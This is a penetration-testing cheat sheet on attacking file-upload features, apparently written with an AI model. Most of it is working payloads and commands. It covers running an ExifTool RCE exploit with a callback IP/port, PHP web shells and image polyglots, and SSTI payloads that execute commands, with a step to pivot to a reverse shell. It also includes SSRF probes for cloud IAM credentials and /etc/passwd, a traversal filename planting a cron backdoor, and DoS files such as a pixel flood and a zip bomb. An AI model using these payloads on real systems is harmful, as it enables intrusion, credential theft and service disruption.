Many apps run **exiftool** on uploads to *strip* metadata — so the tool meant to sanitise your file is the one that executes it. ExifTool 7.44–12.23 evals attacker-controlled DjVu annotation metadata: a crafted image (commonly a `.jpg` carrying an embedded DjVu `ANT` chunk) injects Perl that runs the instant exiftool parses it. This is the bug that gave RCE on GitLab uploads.

```bash
git clone https://github.com/convisolabs/CVE-2021-22204-exiftool
cd CVE-2021-22204-exiftool
sudo apt install djvulibre-bin        # the script shells out to bzz + djvumake (and exiftool)
# set ip = / port = at the top of exploit.py (defaults 127.0.0.1 / 9090), then:
python3 exploit.py                    # rewrites the repo's image.jpg IN PLACE with the payload
# Upload image.jpg — fires the moment the server runs exiftool on it
```

> [!tip] This closes the loop with the two above: **ImageMagick, Ghostscript, and exiftool** are the three upload-processing tools a "safe" pipeline commonly runs on your file — an images-only whitelist does not protect any of them, because they sniff content. If uploads are accepted but never executed as web pages, test all three before concluding the endpoint is inert.

> [!warning] Patched in ExifTool 12.24 (Apr 2021). `exiftool -ver` on the target (or a version banner in an error) tells you where it sits — the injection is silent, so version-check rather than spray.

---

## DoS via File Upload

```bash
# Pixel flooding — a tiny PNG whose header CLAIMS huge dimensions. Don't render a real
# 65500x65500 image locally (that's the ~12 GB on YOUR box); patch the IHDR of a 1x1 PNG:
convert -size 1x1 xc:white small.png
python3 -c "
import struct,zlib; d=bytearray(open('small.png','rb').read())
d[16:24]=struct.pack('>II',65500,65500)                          # width, height
d[29:33]=struct.pack('>I',zlib.crc32(bytes(d[12:29]))&0xffffffff) # fix the IHDR CRC
open('flood.png','wb').write(d)"
file flood.png     # 294 bytes -> 'PNG image data, 65500 x 65500' (verified)
# ImageMagick with sane policy limits refuses it ('width exceeds user limit') — that refusal
# is itself the tell that the target has resource limits; raw GD/PIL pipelines often don't

# Zip bomb — nested archives that expand to huge size
# 42.zip = 42kb → 42 nested layers → 4.5 petabytes uncompressed
# Download: https://www.unforgettable.dk/42.zip

# Large file
dd if=/dev/urandom of=bigfile.bin bs=1M count=1000

# Directory traversal overwrite (if path not sanitized)
# filename: ../../../../../../etc/cron.d/backdoor
```

---

## SSTI via Template Upload

If the application accepts template files and renders them server-side (Jinja2, Twig, Freemarker, etc.), uploading a malicious template leads to SSTI → RCE.

### Identify the engine

| Engine | Probe payload | Expected output |
|---|---|---|
| Jinja2 (Python) | `{{7*7}}` | `49` |
| Twig (PHP) | `{{7*7}}` | `49` |
| Freemarker (Java) | `${7*7}` | `49` |
| Mako (Python) | `${7*7}` | `49` |
| Handlebars (Node) | `{{7*7}}` | (no eval — different bypass) |

### Jinja2 RCE payload

```jinja2
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

```jinja2
{{''.__class__.__mro__[1].__subclasses__()[401]('id',shell=True,stdout=-1).communicate()[0].decode()}}
# [401] = subprocess.Popen on ONE specific build — the index differs per Python/app; list
# {{''.__class__.__mro__[1].__subclasses__()}} first and find Popen's position
```

### Twig RCE payload

```twig
{{['id']|filter('system')}}
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}   {# Twig 1.x only #}
```

### Freemarker RCE payload

```freemarker
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
```

### Workflow

```bash
1. Upload a template file (e.g., .html, .twig, .j2, .ftl)
2. If rendered — embed probe payload {{7*7}} or ${7*7}
3. Identify engine from output or error messages
4. Escalate with RCE payload
5. Pivot to reverse shell
```

---

## Upload from URL (SSRF)

Some upload forms accept a remote URL to fetch the file. The server-side fetch is an SSRF vector.

```bash
# Common form field names
url=  source=  remote=  fetch=  image_url=  download=
```

### Internal network probe

```bash
# Cloud metadata
url=http://169.254.169.254/latest/meta-data/
url=http://169.254.169.254/latest/meta-data/iam/security-credentials/

# Internal services
url=http://127.0.0.1:80/
url=http://127.0.0.1:8080/
url=http://127.0.0.1:6379/        # Redis
url=http://127.0.0.1:27017/       # MongoDB
url=http://192.168.1.1/           # Internal router

# File read via file:// (if not filtered)
url=file:///etc/passwd
url=file:///var/www/html/config.php
```

### Filter bypass for SSRF

```bash
# IP encoding alternatives for 127.0.0.1
url=http://0x7f000001/
url=http://2130706433/
url=http://127.1/
url=http://[::1]/
url=http://localhost/

# DNS rebinding — resolves to external first, then internal on retry
# Use tools like rebind.it or singularity of origin
```

### Detect via OOB

```bash
# Use interactsh or Burp Collaborator
url=http://<collaborator-url>/test
# If you get a DNS/HTTP callback → SSRF confirmed
```

---

## Checklist

```bash
[ ] Upload benign file — confirm upload works and find the upload path
[ ] Upload minimal PHP shell directly — check if it executes
[ ] Client-side bypass: remove JS validation, intercept with Burp
[ ] Fuzz extensions with web-extensions.txt (blacklist bypass)
[ ] Try case sensitivity: shell.PHP, shell.Php (pays off on IIS / AddHandler configs — Debian Apache serves it as source)
[ ] Try double extension: shell.jpg.php (unanchored filter), shell.php.jpg (AddHandler configs only)
[ ] A 200 that returns YOUR PHP SOURCE = uploaded but the extension isn't executed — change extension, not payload
[ ] Windows target? → trailing dot/space (shell.aspx. / shell.aspx␠), ADS (shell.aspx::$DATA), IIS6 semicolon (shell.asp;.jpg)
[ ] Try null byte: shell.php%00.jpg
[ ] App truncates long names? find its limit, then end ".php" exactly at it (the OS never truncates — >255 = error)
[ ] Generate char injection wordlist and fuzz
[ ] Change Content-Type to image/jpeg — fuzz full list
[ ] Add magic bytes — GIF89a (reliable; passes file + getimagesize); confirm with `file` before upload
[ ] Inject PHP into real image via exiftool (polyglot)
[ ] Traversal in the multipart filename itself (../../shell.php) — escape upload dir / overwrite
[ ] Try .htaccess upload (Apache — needs AllowOverride FileInfo) / web.config (IIS — needs classic ASP for the .config trick)
[ ] Discover upload path if not disclosed
[ ] Try LFI+upload chain if LFI exists
[ ] SVG/XXE if image uploads accepted
[ ] XSS in filename — app reflects filename in response? try "><img src=x onerror=alert(1)>.jpg
[ ] Race condition if validation window exists
[ ] Zip/tar upload? → test Zip Slip path traversal
[ ] Image processing on server? → test ImageTragick (MVG/SVG), CVE-2022-44268 (PNG file read), CVE-2023-36664 (EPS → Ghostscript RCE)
[ ] Metadata stripped with exiftool? → CVE-2021-22204 (DjVu-in-JPEG → RCE, ExifTool ≤12.23)
[ ] Processed image returned to you? → required for the CVE-2022-44268 read-back
[ ] Template files accepted? → test SSTI ({{7*7}}, ${7*7})
[ ] Upload-from-URL field? → test SSRF (127.0.0.1, metadata, file://)
```

---

## Quick Reference

| Goal | Payload / Command |
|---|---|
| Minimal PHP shell | `<?php system($_GET['cmd']); ?>` |
| Blacklist bypass — alt extensions | `.phtml .phar` execute on Debian defaults; `.php5/.pht/.phtm` only on configs that map them (`.phps` = 403 on Debian) |
| Double extension | `shell.jpg.php` (unanchored filter) · `shell.php.jpg` (only with `AddHandler`) |
| Null byte truncation (legacy) | `shell.php%00.jpg` |
| Windows trailing-dot / ADS | `shell.aspx.` or `shell.aspx::$DATA` → stored as `shell.aspx` |
| Fuzz extensions | Burp *Copy to file* → `filename="shellFUZZ"` → `ffuf -request req.txt -request-proto http -w web-extensions.txt:FUZZ -fr 'not allowed'` (ffuf has no `-F`) |
| Content-Type bypass | Change `Content-Type: application/x-php` → `image/jpeg` in Burp |
| MIME/magic-byte bypass (reliable) | `printf 'GIF89a\n' > shell.php; echo '<?php system($_GET["cmd"]); ?>' >> shell.php` (JPEG needs `\xff\xd8\xff\xe0`, not 3 bytes) |
| Hex-edit header in place (length-preserving) | Burp **Hex** tab on the upload, or `xxd f > f.hex` → edit offset 0 → `xxd -r f.hex > f` |
| EXIF-embedded payload | `exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg -o shell.jpg` |
| .htaccess upload (Apache) | `AddType application/x-httpd-php .jpg` — works only under `AllowOverride FileInfo` (Debian default `None`) |
| Polyglot JPG+PHP | `cat real.jpg shell.php > polyglot.php` |
| Discover upload path | `ffuf -u http://target.com/FUZZ/shell.php -w raft-medium-directories.txt -mc 200` |
| LFI + upload chain | Upload `shell.php.jpg` → `?file=../uploads/shell.php.jpg&cmd=id` |
| SVG XXE | `<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>` |
| Stored XSS via filename | `"><img src=x onerror=alert(window.origin)>.jpg` |
| Filename path traversal (direct) | `filename="../../../var/www/html/shell.php"` in the multipart part |
| Zip Slip path traversal | `python2 evilarc/evilarc.py shell.php -o unix -d 6 -p var/www/html/ -f evil.zip` |
| ImageMagick PNG file read (CVE-2022-44268) | `python3 CVE-2022-44268.py /etc/passwd` → upload `output.png` → fetch result → `python3 rawprofile.py out.png` |
| Ghostscript RCE via ImageMagick (CVE-2023-36664) | `python3 CVE_2023_36664_exploit.py --generate -x eps -f exploit --payload "<cmd>"` (GS ≤ 10.01.2) |
| ExifTool RCE (CVE-2021-22204) | convisolabs PoC → crafted DjVu-in-JPEG → RCE when server runs exiftool (≤12.23) |
| SSTI probe (post-upload template render) | `{{7*7}}` (Jinja2/Twig) or `${7*7}` (Freemarker/Mako) |
| Upload-from-URL SSRF | `url=http://169.254.169.254/latest/meta-data/` |

---

*Created: 2026-03-02*
*Updated: 2026-10-11*
*Model: claude-opus-5-5*
